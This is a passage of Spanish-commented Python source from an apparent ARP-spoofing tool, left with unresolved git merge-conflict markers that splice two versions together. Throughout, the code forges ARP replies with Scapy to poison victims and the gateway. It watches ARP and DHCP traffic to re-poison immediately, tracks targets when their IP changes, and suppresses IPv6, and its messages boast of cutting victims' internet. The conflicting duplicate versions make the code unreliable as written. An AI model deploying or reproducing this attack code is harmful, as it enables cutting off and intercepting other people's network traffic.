                    return
                arp = pkt[ARP]
                if arp.op not in (1, 2):
                    return

                pkt_hwsrc = (arp.hwsrc or "").lower().replace("-", ":")
                if not _is_unicast_mac(pkt_hwsrc) or pkt_hwsrc == mac_src_norm:
                    return

                pkt_psrc = arp.psrc or ""
                pkt_pdst = arp.pdst or ""
                eth_dst = (pkt[Ether].dst or "").lower().replace("-", ":") if pkt.haslayer(Ether) else ""

                with lock:
                    ip_act = estado["ip"]
                    mac_act = estado["mac"]
                    mac_gw = estado["mac_gw_real"]
                    online = estado["online"]
                    if not mac_gw and pkt_psrc == gateway:
                        mac_gw = pkt_hwsrc
                        estado["mac_gw_real"] = mac_gw

                if not online:
                    return

                mac_act_norm = (mac_act or "").lower().replace("-", ":")
                mac_gw_norm = (mac_gw or "").lower().replace("-", ":")

                if arp.op == 1:  # who-has
                    # Caso 1: Víctima (o probe con 0.0.0.0) pregunta por el gateway → responder a la VÍCTIMA
                    if pkt_pdst == gateway and (pkt_psrc == ip_act or pkt_hwsrc == mac_act_norm):
                        batch = self._pkts_envenenar_victima(ip_act, mac_act, gateway, mac_src)
                        if mac_gw_norm:
                            batch.extend(self._pkts_envenenar_gateway(ip_act, mac_gw_norm, gateway, mac_src))
                        if batch:
                            sendp(batch, iface=active_iface, verbose=0)
                        return

                    # Caso 3: Gateway pregunta por la víctima → responder al GATEWAY
                    if pkt_pdst == ip_act:
                        batch = []
                        if mac_gw_norm:
                            batch.extend(self._pkts_envenenar_gateway(ip_act, mac_gw_norm, gateway, mac_src))
                        if pkt_psrc == gateway or pkt_hwsrc == mac_gw_norm:
                            batch.extend(self._pkts_envenenar_victima(ip_act, mac_act, gateway, mac_src))
                        if batch:
                            sendp(batch, iface=active_iface, verbose=0)
                        return

                elif arp.op == 2:  # is-at
                    # Caso 2: El gateway real responde (a la víctima o GARP broadcast) con su MAC legítima
                    if pkt_psrc == gateway and (not mac_gw_norm or pkt_hwsrc == mac_gw_norm):
                        if pkt_pdst == ip_act or eth_dst in (mac_act_norm, "ff:ff:ff:ff:ff:ff"):
                            batch = self._pkts_envenenar_victima(ip_act, mac_act, gateway, mac_src)
                            if mac_gw_norm:
                                batch.extend(self._pkts_envenenar_gateway(ip_act, mac_gw_norm, gateway, mac_src))
                            if batch:
                                sendp(batch, iface=active_iface, verbose=0)
                        return

                    # Caso 4: La víctima responde al gateway con su MAC real
                    if pkt_psrc == ip_act and pkt_hwsrc == mac_act_norm and mac_gw_norm:
                        if pkt_pdst == gateway or eth_dst in (mac_gw_norm, "ff:ff:ff:ff:ff:ff"):
                            pkts_g = self._pkts_envenenar_gateway(ip_act, mac_gw_norm, gateway, mac_src)
                            if pkts_g:
                                sendp(pkts_g, iface=active_iface, verbose=0)
                        return

            except Exception:
                pass

        try:
            sniff(
                filter="arp",
                prn=_responder,
                stop_filter=lambda _: stop_event.is_set() or not _estado["arp"].is_set(),
                store=False,
                iface=active_iface
            )
        except Exception:
            pass

    # ── Monitor ARP Reactivo (Multi-Target) ───────────────────────────
    def _arp_monitor_multi(self, targets, lock, gateway, mac_src, mac_gw_real,
                           active_iface, ipv6_kill, write_callback, stop_event=None):
        """Monitorea paquetes ARP (op=1 y op=2) reactivamente para múltiples objetivos simultáneos."""
        try:
            from scapy.all import sniff, ARP, Ether, sendp
        except ImportError:
            return

        stop_event = stop_event or threading.Event()
        mac_src_norm = mac_src.lower().replace("-", ":")
        mac_gw_norm = (mac_gw_real or "").lower().replace("-", ":")

        def _responder_multi(pkt):
            if stop_event.is_set() or not _estado["arp"].is_set():
                return
            try:
                if not pkt.haslayer(ARP):
                    return
                arp = pkt[ARP]
                if arp.op not in (1, 2):
                    return

                pkt_hwsrc = (arp.hwsrc or "").lower().replace("-", ":")
                if not _is_unicast_mac(pkt_hwsrc) or pkt_hwsrc == mac_src_norm:
                    return

                pkt_psrc = arp.psrc or ""
                pkt_pdst = arp.pdst or ""
                eth_dst = (pkt[Ether].dst or "").lower().replace("-", ":") if pkt.haslayer(Ether) else ""

                with lock:
                    snapshot = {ip: dict(info) for ip, info in targets.items() if info.get("online")}

                if arp.op == 1:  # who-has
                    # Caso 1: Una víctima pregunta por el gateway → envenenar a ESA VÍCTIMA
                    if pkt_pdst == gateway:
                        victim_ip = pkt_psrc if pkt_psrc in snapshot else None
                        victim_mac = snapshot[victim_ip]["mac"] if victim_ip else None
                        if not victim_ip:
                            for ip_v, info_v in snapshot.items():
                                if (info_v["mac"] or "").lower().replace("-", ":") == pkt_hwsrc:
                                    victim_ip = ip_v
                                    victim_mac = info_v["mac"]
                                    break
                        if victim_ip and victim_mac:
                            batch = self._pkts_envenenar_victima(victim_ip, victim_mac, gateway, mac_src)
                            if mac_gw_norm:
                                batch.extend(self._pkts_envenenar_gateway(victim_ip, mac_gw_norm, gateway, mac_src))
                            if batch:
                                sendp(batch, iface=active_iface, verbose=0)
                        return

                    # Caso 3: Alguien (gateway) pregunta por una víctima → envenenar al GATEWAY
                    if pkt_pdst in snapshot:
                        info = snapshot[pkt_pdst]
                        batch = []
                        if mac_gw_norm:
                            batch.extend(self._pkts_envenenar_gateway(pkt_pdst, mac_gw_norm, gateway, mac_src))
                        batch.extend(self._pkts_envenenar_victima(pkt_pdst, info["mac"], gateway, mac_src))
                        if batch:
                            sendp(batch, iface=active_iface, verbose=0)
                        return

                elif arp.op == 2:  # is-at
                    # Caso 2: Gateway real responde con su MAC legítima
                    if pkt_psrc == gateway and (not mac_gw_norm or pkt_hwsrc == mac_gw_norm):
                        if pkt_pdst in snapshot:
                            info = snapshot[pkt_pdst]
                            batch = self._pkts_envenenar_victima(pkt_pdst, info["mac"], gateway, mac_src)
                            if mac_gw_norm:
                                batch.extend(self._pkts_envenenar_gateway(pkt_pdst, mac_gw_norm, gateway, mac_src))
                            if batch:
                                sendp(batch, iface=active_iface, verbose=0)
                        elif eth_dst == "ff:ff:ff:ff:ff:ff" or pkt_pdst == gateway:
                            batch = []
                            for ip_v, info_v in snapshot.items():
                                batch.extend(self._pkts_envenenar_victima(ip_v, info_v["mac"], gateway, mac_src))
                            if batch:
                                sendp(batch, iface=active_iface, verbose=0)
                        return

                    # Caso 4: Víctima responde al gateway con su MAC real
                    if pkt_psrc in snapshot and mac_gw_norm:
                        if pkt_pdst == gateway or eth_dst in (mac_gw_norm, "ff:ff:ff:ff:ff:ff"):
                            pkts_g = self._pkts_envenenar_gateway(pkt_psrc, mac_gw_norm, gateway, mac_src)
                            if pkts_g:
                                sendp(pkts_g, iface=active_iface, verbose=0)
                        return

            except Exception:
                pass

        try:
            sniff(
                filter="arp",
                prn=_responder_multi,
                stop_filter=lambda _: stop_event.is_set() or not _estado["arp"].is_set(),
                store=False,
                iface=active_iface
            )
        except Exception:
            pass

    # ── Seguimiento Dinámico ──────────────────────────────────────────
    def _seguimiento_loop(self, estado, lock, gateway, mac_src, active_iface, ipv6_kill,
                          write_callback, stop_event=None):
        """Re-resuelve periódicamente el objetivo para seguirlo si cambia de IP."""
        try:
            from scapy.all import sendp
        except ImportError:
            return

        stop_event = stop_event or threading.Event()
        intervalo = _INTERVALO_NORMAL
        ciclos_estable = 0
        ciclos_offline = 0

        while not stop_event.is_set() and _estado["arp"].is_set():
            if stop_event.wait(timeout=intervalo) or not _estado["arp"].is_set():
=======
            # Restaurar ARP de todas las víctimas Y del gateway
            write_callback(f"⟳ Restaurando ARP de {len(targets)} víctima(s) + gateway...\n")
            for ip, info in targets.items():
                self._restore_arp(ip, gateway, info["mac"], mac_gw_real, write_callback)
            write_callback(f"✔ Todas las tablas ARP restauradas.\n")
            # Restaurar IP forwarding
            self._restore_ip_forwarding(write_callback)
            stop_callback()

    # ── Seguimiento dinámico ──────────────────────────────────────────
    def _seguimiento_loop(self, estado, lock, gateway, mac_src, write_callback):
        """Re-resuelve periódicamente el objetivo para seguirlo
        aunque cambie de IP (DHCP / renovación de lease).

        Usa un intervalo adaptativo:
          - Rápido justo después de un cambio de IP (8s)
          - Normal cuando está estable (20s)
          - Lento cuando lleva mucho rato sin cambiar (45s)
          - Reintentos frecuentes cuando está offline (10s)

        Cuando detecta un cambio de IP, envía una RÁFAGA BIDIRECCIONAL
        inmediata para cortar internet en la nueva IP sin esperar al
        bucle principal.
        """
        try:
            from scapy.all import Ether, ARP, sendp
        except ImportError:
            return

        intervalo = _INTERVALO_NORMAL
        ciclos_estable = 0       # Cuántos ciclos sin cambio
        ciclos_offline = 0       # Cuántos ciclos offline consecutivos

        while _estado["arp"].is_set():
            time.sleep(intervalo)
            if not _estado["arp"].is_set():
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                return

            with lock:
                modo = estado["modo"]
                ip_actual = estado["ip"]
                online = estado["online"]

            ip_nueva = None
            metodo_detalle = ""

<<<<<<< HEAD
=======
            # ── Búsqueda según el modo ────────────────────────────────
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
            if modo == "mac":
                with lock:
                    mac_obj = estado["mac"]

<<<<<<< HEAD
                # Pipeline de 3 fases
=======
                # Pipeline de 3 fases para MAC
                # Fase 1: caché ARP (instantáneo)
                from modulos.discovery import _buscar_ip_por_mac_cache
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                ip_nueva = _buscar_ip_por_mac_cache(mac_obj)
                if ip_nueva:
                    metodo_detalle = "caché ARP"
                else:
<<<<<<< HEAD
=======
                    # Fase 2: unicast a última IP conocida
                    from modulos.discovery import _buscar_ip_por_mac_rapido
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                    ip_nueva = _buscar_ip_por_mac_rapido(mac_obj, ip_actual)
                    if ip_nueva:
                        metodo_detalle = "unicast ARP"
                    else:
<<<<<<< HEAD
=======
                        # Fase 3: scan completo L2
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                        from modulos.discovery import _buscar_ip_por_mac as _buscar_full
                        ip_nueva, met = _buscar_full(mac_obj)
                        if ip_nueva:
                            metodo_detalle = met or "scan L2"

            elif modo == "host":
                ip_nueva, met = _resolver_hostname(estado["objetivo"])
                metodo_detalle = met or ""

<<<<<<< HEAD
            # Evaluar cambio de IP
            if ip_nueva and ip_nueva != ip_actual:
=======
            # ── Evaluar resultado ─────────────────────────────────────
            if ip_nueva and ip_nueva != ip_actual:
                # ¡El objetivo cambió de IP!
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                mac_nueva = _obtener_mac(ip_nueva) or estado["mac"]
                fab = _fabricante_mac(mac_nueva)
                with lock:
                    estado["ip"] = ip_nueva
                    estado["mac"] = mac_nueva
                    estado["fabricante"] = fab
                    estado["online"] = True
                    estado["cambios_ip"] += 1
                    estado["ultimo_cambio"] = time.time()
                    mac_gw = estado["mac_gw_real"]
<<<<<<< HEAD

                ciclos_estable = 0
                ciclos_offline = 0
                intervalo = _INTERVALO_MIN

                write_callback(f"⚠ IP cambió: {ip_actual} → {ip_nueva} (vía {metodo_detalle})\n")
                self.logger.log(f"[ARP] Objetivo re-localizado: {ip_actual} → {ip_nueva}", "warn")

                # Inyección suavizada a la nueva IP (Burst Smoothing)
                write_callback(f"  ⚡ Inyección Dual-Vector suavizada → nueva IP {ip_nueva}\n")
                for i in range(2):
                    pkts_v = self._pkts_envenenar_victima(ip_nueva, mac_nueva, gateway, mac_src)
                    if pkts_v:
                        sendp(pkts_v, iface=active_iface, verbose=0)
                    if mac_gw:
                        pkts_g = self._pkts_envenenar_gateway(ip_nueva, mac_gw, gateway, mac_src)
                        if pkts_g:
                            sendp(pkts_g, iface=active_iface, verbose=0)
                    if ipv6_kill and i == 0:
                        pkt_ra = self._pkt_suprimir_ipv6(mac_nueva, mac_src)
                        if pkt_ra:
                            sendp(pkt_ra, iface=active_iface, verbose=0)
                    if i < 1:
                        time.sleep(0.18)

                # Limpieza de IP antigua en el router
                if mac_gw:
                    pkts_old = self._pkts_envenenar_gateway(ip_actual, mac_gw, gateway, mac_src)
                    if pkts_old:
                        sendp(pkts_old, iface=active_iface, verbose=0)

            elif ip_nueva and ip_nueva == ip_actual:
                if not online:
=======
                ciclos_estable = 0
                ciclos_offline = 0
                intervalo = _INTERVALO_MIN  # Escanear rápido tras cambio
                write_callback(
                    f"⚠ IP cambió: {ip_actual} → {ip_nueva} "
                    f"(vía {metodo_detalle})\n"
                )
                self.logger.log(
                    f"[ARP] Objetivo re-localizado: {ip_actual} → {ip_nueva} "
                    f"({metodo_detalle})", "warn"
                )

                # ── RÁFAGA BIDIRECCIONAL inmediata tras cambio de IP ──
                # Cortar internet en la nueva IP ANTES de que el bucle
                # principal envíe su siguiente paquete
                write_callback(f"  ⚡ Ráfaga BIDIRECCIONAL → nueva IP {ip_nueva}\n")
                for _ in range(10):
                    # Envenenar víctima
                    pkt_v = (Ether(src=mac_src, dst=mac_nueva) /
                             ARP(pdst=ip_nueva, hwdst=mac_nueva,
                                 psrc=gateway, hwsrc=mac_src, op=2))
                    sendp(pkt_v, verbose=0)
                    # Envenenar gateway
                    if mac_gw:
                        pkt_g = (Ether(src=mac_src, dst=mac_gw) /
                                 ARP(pdst=gateway, hwdst=mac_gw,
                                     psrc=ip_nueva, hwsrc=mac_src, op=2))
                        sendp(pkt_g, verbose=0)
                    time.sleep(0.03)
                write_callback(f"  ✔ Internet cortado en {ip_nueva}\n")

                # También envenenar la IP ANTIGUA en el gateway por si
                # el gateway aún tiene la ruta cacheada
                if mac_gw:
                    for _ in range(3):
                        pkt_old = (Ether(src=mac_src, dst=mac_gw) /
                                   ARP(pdst=gateway, hwdst=mac_gw,
                                       psrc=ip_actual, hwsrc=mac_src, op=2))
                        sendp(pkt_old, verbose=0)
                        time.sleep(0.03)

            elif ip_nueva and ip_nueva == ip_actual:
                # Sigue en la misma IP — estable
                if not online:
                    # Volvió a estar online
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                    with lock:
                        estado["online"] = True
                        mac_act = estado["mac"]
                        mac_gw = estado["mac_gw_real"]
                    ciclos_offline = 0
<<<<<<< HEAD
                    write_callback(f"✔ Objetivo de vuelta online en {ip_actual} (vía {metodo_detalle})\n")
                    self.logger.log(f"[ARP] Objetivo online: {ip_actual}", "ok")

                    for i in range(2):
                        pkts_v = self._pkts_envenenar_victima(ip_actual, mac_act, gateway, mac_src)
                        if pkts_v:
                            sendp(pkts_v, iface=active_iface, verbose=0)
                        if mac_gw:
                            pkts_g = self._pkts_envenenar_gateway(ip_actual, mac_gw, gateway, mac_src)
                            if pkts_g:
                                sendp(pkts_g, iface=active_iface, verbose=0)
                        if ipv6_kill and i == 0:
                            pkt_ra = self._pkt_suprimir_ipv6(mac_act, mac_src)
                            if pkt_ra:
                                sendp(pkt_ra, iface=active_iface, verbose=0)
                        if i < 1:
                            time.sleep(0.18)

                ciclos_estable += 1
=======
                    write_callback(
                        f"✔ Objetivo de vuelta online en {ip_actual} "
                        f"(vía {metodo_detalle})\n"
                    )
                    self.logger.log(
                        f"[ARP] Objetivo online: {ip_actual}", "ok"
                    )
                    # Re-envenenar inmediatamente al volver online
                    write_callback(f"  ⚡ Re-envenenando bidireccional...\n")
                    for _ in range(8):
                        pkt_v = (Ether(src=mac_src, dst=mac_act) /
                                 ARP(pdst=ip_actual, hwdst=mac_act,
                                     psrc=gateway, hwsrc=mac_src, op=2))
                        sendp(pkt_v, verbose=0)
                        if mac_gw:
                            pkt_g = (Ether(src=mac_src, dst=mac_gw) /
                                     ARP(pdst=gateway, hwdst=mac_gw,
                                         psrc=ip_actual, hwsrc=mac_src, op=2))
                            sendp(pkt_g, verbose=0)
                        time.sleep(0.03)

                ciclos_estable += 1
                # Adaptar intervalo: más lento cuanto más estable
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                if ciclos_estable > 10:
                    intervalo = _INTERVALO_MAX
                elif ciclos_estable > 3:
                    intervalo = _INTERVALO_NORMAL
                else:
                    intervalo = _INTERVALO_MIN

            elif ip_nueva is None:
<<<<<<< HEAD
                ciclos_offline += 1
                ciclos_estable = 0
                intervalo = _INTERVALO_OFFLINE

                if ciclos_offline == 1:
                    with lock:
                        estado["online"] = False
                    write_callback(f"⌛ Objetivo no visible (¿dormido/fuera de rango?)...\n")
                    self.logger.log(f"[ARP] Objetivo offline: {ip_actual}", "warn")
                elif ciclos_offline % 6 == 0:
                    mins = (ciclos_offline * _INTERVALO_OFFLINE) // 60
                    write_callback(f"⌛ Objetivo offline ({mins}+ min). Seguirá buscando...\n")

    def _dhcp_watcher(self, estado, lock, gateway, mac_src, active_iface, ipv6_kill,
                      write_callback, stop_event=None):
        """Monitorea paquetes DHCP ACK para detectar cambios dinámicos de IP en tiempo real."""
        try:
            from scapy.all import sniff, DHCP, BOOTP, sendp
        except ImportError:
            return

        stop_event = stop_event or threading.Event()

        def _procesar(pkt):
            if stop_event.is_set() or not _estado["arp"].is_set():
                return
            try:
                if DHCP not in pkt or BOOTP not in pkt:
                    return

=======
                # Objetivo no visible
                ciclos_offline += 1
                ciclos_estable = 0
                intervalo = _INTERVALO_OFFLINE  # Reintentar rápido

                if ciclos_offline == 1:
                    # Primera vez offline
                    with lock:
                        estado["online"] = False
                    write_callback(
                        f"⌛ Objetivo no visible (¿dormido/fuera de rango?)...\n"
                    )
                    self.logger.log(
                        f"[ARP] Objetivo offline: {ip_actual}", "warn"
                    )
                elif ciclos_offline % 6 == 0:
                    # Cada ~60s recordar que sigue offline
                    mins = (ciclos_offline * _INTERVALO_OFFLINE) // 60
                    write_callback(
                        f"⌛ Objetivo offline ({mins}+ min). "
                        f"Seguirá buscando...\n"
                    )

    # ── DHCP Sniffer pasivo ───────────────────────────────────────────
    def _dhcp_watcher(self, estado, lock, gateway, mac_src, write_callback):
        """Monitorea paquetes DHCP ACK para detectar cambios de IP
        instantáneamente, sin necesidad de escanear la red.

        Complementa al _seguimiento_loop: el sniffer detecta cambios
        en tiempo real (~0ms), y el polling sirve como fallback.

        Cuando detecta un cambio, envía una RÁFAGA BIDIRECCIONAL
        inmediata para cortar internet en la nueva IP.
        """
        try:
            from scapy.all import sniff, DHCP, IP, Ether, BOOTP, ARP, sendp
        except ImportError:
            return

        def _procesar(pkt):
            """Callback para cada paquete DHCP capturado."""
            if not _estado["arp"].is_set():
                return
            try:
                if DHCP not in pkt:
                    return

                # Buscar message-type en las opciones DHCP
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                msg_type = None
                for opt in pkt[DHCP].options:
                    if isinstance(opt, tuple) and opt[0] == "message-type":
                        msg_type = opt[1]
                        break

                if msg_type != 5:  # Solo DHCP ACK
                    return

<<<<<<< HEAD
                mac_raw = pkt[BOOTP].chaddr[:6]
                mac_cliente = ":".join(f"{b:02x}" for b in mac_raw).lower()
=======
                # Extraer MAC del cliente desde BOOTP
                if BOOTP in pkt:
                    mac_raw = pkt[BOOTP].chaddr[:6]
                    mac_cliente = ":".join(f"{b:02x}" for b in mac_raw)
                else:
                    return

                # Extraer IP asignada (yiaddr = your IP address)
>>>>>>> dea7042ecbd12bc4a834de86457ffd46b262f3fe
                ip_asignada = pkt[BOOTP].yiaddr
                if not ip_asignada or ip_asignada == "0.0.0.0":
                    return

<<<<<<< HEAD
                with lock:
                    mac_objetivo = (_normalizar_mac(estado.get("mac")) or "").lower()
                    ip_actual = estado.get("ip")
                    mac_gw = estado.get("mac_gw_real")

                if mac_cliente == mac_objetivo and ip_asignada != ip_actual:
                    with lock:
                        old_ip = estado["ip"]
                        estado["ip"] = ip_asignada
                        estado["online"] = True
                        estado["cambios_ip"] += 1
                        estado["ultimo_cambio"] = time.time()

                    write_callback(f"⚡ DHCP ACK detectó cambio: {old_ip} → {ip_asignada}\n")
                    self.logger.log(f"[ARP] DHCP ACK: {old_ip} → {ip_asignada}", "warn")

                    # Ráfaga suave bidireccional inmediata
                    for i in range(2):
                        pkts_v = self._pkts_envenenar_victima(ip_asignada, mac_cliente, gateway, mac_src)
                        if pkts_v:
                            sendp(pkts_v, iface=active_iface, verbose=0)
                        if mac_gw:
                            pkts_g = self._pkts_envenenar_gateway(ip_asignada, mac_gw, gateway, mac_src)
                            if pkts_g:
                                sendp(pkts_g, iface=active_iface, verbose=0)
                        if ipv6_kill and i == 0:
                            pkt_ra = self._pkt_suprimir_ipv6(mac_cliente, mac_src)
                            if pkt_ra:
                                sendp(pkt_ra, iface=active_iface, verbose=0)
                        if i < 1:
                            time.sleep(0.18)
            except Exception:
                pass

        try:
            sniff(filter="udp and (port 67 or port 68)", prn=_procesar,
                  stop_filter=lambda _: stop_event.is_set() or not _estado["arp"].is_set(),
                  store=False, iface=active_iface)
        except Exception:
            pass

    def _enviar_garp(self, ip_gateway, mac_src, target_macs, active_iface, write_callback):
        """Envía Gratuitous ARP selectivo o broadcast."""
        try:
            from scapy.all import Ether, ARP, Padding, sendp
            for t_mac in (target_macs or ["ff:ff:ff:ff:ff:ff"]):
                pkt = (Ether(src=mac_src, dst=t_mac) /
                       ARP(op=2, psrc=ip_gateway, hwsrc=mac_src, pdst=ip_gateway, hwdst=t_mac) /
                       Padding(load=b'\x00' * 18))
                sendp(pkt, iface=active_iface, verbose=0)
            if write_callback:
                write_callback("  📡 GARP transmitido\n")
        except Exception:
            pass

    def _verificar_efectividad_unicast(self, ip_victima, mac_victima, active_iface=None):
        """Comprueba si la víctima sigue activa usando unicast directo."""
=======
                mac_norm = _normalizar_mac(mac_cliente)
                with lock:
                    mac_objetivo = _normalizar_mac(estado["mac"])
                    ip_actual = estado["ip"]
                    mac_gw = estado["mac_gw_real"]

                if mac_norm == mac_objetivo:
                    if ip_asignada != ip_actual:
                        # ¡El objetivo recibió una IP nueva!
                        mac_nueva = _obtener_mac(ip_asignada) or mac_cliente
                        fab = _fabricante_mac(mac_nueva)
                        with lock:
                            old_ip = estado["ip"]
                            estado["ip"] = ip_asignada
                            estado["mac"] = mac_nueva
                            estado["fabricante"] = fab
                            estado["online"] = True
                            estado["cambios_ip"] += 1
                            estado["ultimo_cambio"] = time.time()
                        write_callback(
                            f"⚡ DHCP detectó cambio: {old_ip} → {ip_asignada} "
                            f"(instantáneo)\n"
                        )
                        self.logger.log(
                            f"[ARP] DHCP ACK: {old_ip} → {ip_asignada}", "warn"
                        )

                        # RÁFAGA BIDIRECCIONAL inmediata
                        write_callback(f"  ⚡ Cortando internet en {ip_asignada}...\n")
                        for _ in range(10):
                            pkt_v = (Ether(src=mac_src, dst=mac_nueva) /
                                     ARP(pdst=ip_asignada, hwdst=mac_nueva,
                                         psrc=gateway, hwsrc=mac_src, op=2))
                            sendp(pkt_v, verbose=0)
                            if mac_gw:
                                pkt_g = (Ether(src=mac_src, dst=mac_gw) /
                                         ARP(pdst=gateway, hwdst=mac_gw,
                                             psrc=ip_asignada, hwsrc=mac_src, op=2))
                                sendp(pkt_g, verbose=0)
                            time.sleep(0.03)

                        # Envenenar IP antigua en el gateway
                        if mac_gw:
                            for _ in range(3):
                                pkt_old = (Ether(src=mac_src, dst=mac_gw) /
                                           ARP(pdst=gateway, hwdst=mac_gw,
                                               psrc=old_ip, hwsrc=mac_src, op=2))
                                sendp(pkt_old, verbose=0)

                        write_callback(f"  ✔ Internet cortado en nueva IP\n")

                    else:
                        # Misma IP: DHCP ACK de renovación sin cambio.
                        # Aún así, re-envenenar por si la renovación
                        # hizo que la víctima verificara su gateway
                        mac_act = mac_norm
                        for _ in range(5):
                            pkt_v = (Ether(src=mac_src, dst=mac_act) /
                                     ARP(pdst=ip_asignada, hwdst=mac_act,
                                         psrc=gateway, hwsrc=mac_src, op=2))
                            sendp(pkt_v, verbose=0)
                            if mac_gw:
                                pkt_g = (Ether(src=mac_src, dst=mac_gw) /
                                         ARP(pdst=gateway, hwdst=mac_gw,
                                             psrc=ip_asignada, hwsrc=mac_src, op=2))
                                sendp(pkt_g, verbose=0)
                            time.sleep(0.03)

            except Exception:
                pass  # No romper el sniffer por errores puntuales

        try:
            sniff(
                filter="udp and (port 67 or port 68)",
                prn=_procesar,
                stop_filter=lambda _: not _estado["arp"].is_set(),
                store=False
            )
        except Exception:
            pass  # Si el sniffer DHCP falla, el polling sigue funcionando

    # ── Monitor reactivo BIDIRECCIONAL ────────────────────────────────
    def _arp_monitor(self, estado, lock, gateway, mac_src, write_callback):
        """Monitorea tráfico ARP y re-envenena inmediatamente si:
          1. La víctima pregunta por el gateway (who-has, op=1)
          2. El gateway real responde con su MAC legítima (is-at, op=2)
             → La víctima restauraría su caché, hay que re-envenenar.
          3. El gateway pregunta por la víctima (who-has, op=1)
             → Re-envenenar gateway para que no localice a la víctima.
          4. La víctima responde al gateway con su MAC real
             → Re-envenenar gateway para sobrescribir la respuesta.

        BIDIRECCIONAL: se re-envenena SIEMPRE en ambas direcciones
        para mantener el corte total de internet.
        """
        try:
            from scapy.all import ARP, Ether, sniff, sendp
        except ImportError:
            return

        def _construir_pkt_victima(ip_dst, mac_dst):
            return (Ether(src=mac_src, dst=mac_dst) /
                    ARP(pdst=ip_dst, hwdst=mac_dst,
                        psrc=gateway, hwsrc=mac_src, op=2))

        def _construir_pkt_gateway(ip_victima, mac_gw):
            if not mac_gw:
                return None
            return (Ether(src=mac_src, dst=mac_gw) /
                    ARP(pdst=gateway, hwdst=mac_gw,
                        psrc=ip_victima, hwsrc=mac_src, op=2))

        def _react(p):
            if not _estado["arp"].is_set():
                return
            if ARP not in p:
                return

            with lock:
                ip_act, mac_act = estado["ip"], estado["mac"]
                mac_gw = estado.get("mac_gw_real")

            # ── Caso 1: la víctima pregunta "¿quién es el gateway?" ──
            # Respondemos inmediatamente con nuestra MAC falsa
            # Y también re-envenenamos al gateway
            if p[ARP].op == 1:  # who-has
                if p[ARP].psrc == ip_act and p[ARP].pdst == gateway:
                    # Envenenar víctima (respuesta rápida)
                    sendp(_construir_pkt_victima(ip_act, mac_act),
                          verbose=0, count=5)
                    # Envenenar gateway también
                    pkt_gw = _construir_pkt_gateway(ip_act, mac_gw)
                    if pkt_gw:
                        sendp(pkt_gw, verbose=0, count=3)

                # ── Caso 3: el gateway pregunta por la víctima ────────
                # Re-envenenar gateway para que no localice la víctima
                elif p[ARP].psrc == gateway and p[ARP].pdst == ip_act:
                    pkt_gw = _construir_pkt_gateway(ip_act, mac_gw)
                    if pkt_gw:
                        sendp(pkt_gw, verbose=0, count=5)
                    # También re-envenenar víctima
                    sendp(_construir_pkt_victima(ip_act, mac_act),
                          verbose=0, count=3)

            # ── Caso 2: el gateway real responde con su MAC legítima ─
            # Esto sobrescribiría nuestro envenenamiento → re-envenenar
            elif p[ARP].op == 2:  # is-at
                if p[ARP].psrc == gateway and mac_gw:
                    # El gateway está respondiendo con su MAC real
                    if p[ARP].hwsrc == mac_gw:
                        # Si va dirigido a la víctima o es broadcast
                        dst = p[Ether].dst if Ether in p else ""
                        if dst == mac_act or dst == "ff:ff:ff:ff:ff:ff":
                            # Re-envenenar AMBAS direcciones
                            sendp(_construir_pkt_victima(ip_act, mac_act),
                                  verbose=0, count=5)
                            pkt_gw = _construir_pkt_gateway(ip_act, mac_gw)
                            if pkt_gw:
                                sendp(pkt_gw, verbose=0, count=3)

                # ── Caso 4: la víctima responde con su MAC real ──────
                # El gateway recuperaría la ruta real → re-envenenar
                elif p[ARP].psrc == ip_act:
                    if p[ARP].hwsrc == mac_act:
                        dst = p[Ether].dst if Ether in p else ""
                        if dst == mac_gw or dst == "ff:ff:ff:ff:ff:ff":
                            # Re-envenenar gateway
                            pkt_gw = _construir_pkt_gateway(ip_act, mac_gw)
                            if pkt_gw:
                                sendp(pkt_gw, verbose=0, count=5)
                            # También re-envenenar víctima
                            sendp(_construir_pkt_victima(ip_act, mac_act),
                                  verbose=0, count=3)

        sniff(filter="arp", prn=_react,
              stop_filter=lambda _: not _estado["arp"].is_set(), store=False)

    # ── Monitor reactivo multi-target BIDIRECCIONAL ───────────────────
    def _arp_monitor_multi(self, targets, lock, gateway, mac_src,
                           mac_gw_real, write_callback):
        """Monitor reactivo BIDIRECCIONAL para ataque multi-target.
        Vigila si CUALQUIER víctima pregunta por el gateway, si el
        gateway pregunta por alguna víctima, y si alguno responde
        con su MAC real → re-envenena de inmediato en ambas direcciones.
        """
        try:
            from scapy.all import ARP, Ether, sniff, sendp
        except ImportError:
            return

        def _react(p):
            if not _estado["arp"].is_set():
                return
            if ARP not in p:
                return

            # ── Caso 1: alguna víctima pregunta por el gateway ────────
            if p[ARP].op == 1:  # who-has
                src_ip = p[ARP].psrc
                dst_ip = p[ARP].pdst

                if dst_ip == gateway:
                    with lock:
                        if src_ip in targets:
                            info = targets[src_ip]
                            # Envenenar víctima
                            pkt_v = (Ether(src=mac_src, dst=info["mac"]) /
                                     ARP(pdst=src_ip, hwdst=info["mac"],
                                         psrc=gateway, hwsrc=mac_src, op=2))
                            sendp(pkt_v, verbose=0, count=5)
                            # Envenenar gateway
                            if mac_gw_real:
                                pkt_g = (Ether(src=mac_src, dst=mac_gw_real) /
                                         ARP(pdst=gateway, hwdst=mac_gw_real,
                                             psrc=src_ip, hwsrc=mac_src, op=2))
                                sendp(pkt_g, verbose=0, count=3)

                # El gateway pregunta por alguna víctima
                elif src_ip == gateway:
                    with lock:
                        if dst_ip in targets:
                            info = targets[dst_ip]
                            # Envenenar gateway
                            if mac_gw_real:
                                pkt_g = (Ether(src=mac_src, dst=mac_gw_real) /
                                         ARP(pdst=gateway, hwdst=mac_gw_real,
                                             psrc=dst_ip, hwsrc=mac_src, op=2))
                                sendp(pkt_g, verbose=0, count=5)
                            # Envenenar víctima
                            pkt_v = (Ether(src=mac_src, dst=info["mac"]) /
                                     ARP(pdst=dst_ip, hwdst=info["mac"],
                                         psrc=gateway, hwsrc=mac_src, op=2))
                            sendp(pkt_v, verbose=0, count=3)

            # ── Caso 2: gateway responde con su MAC real ──────────────
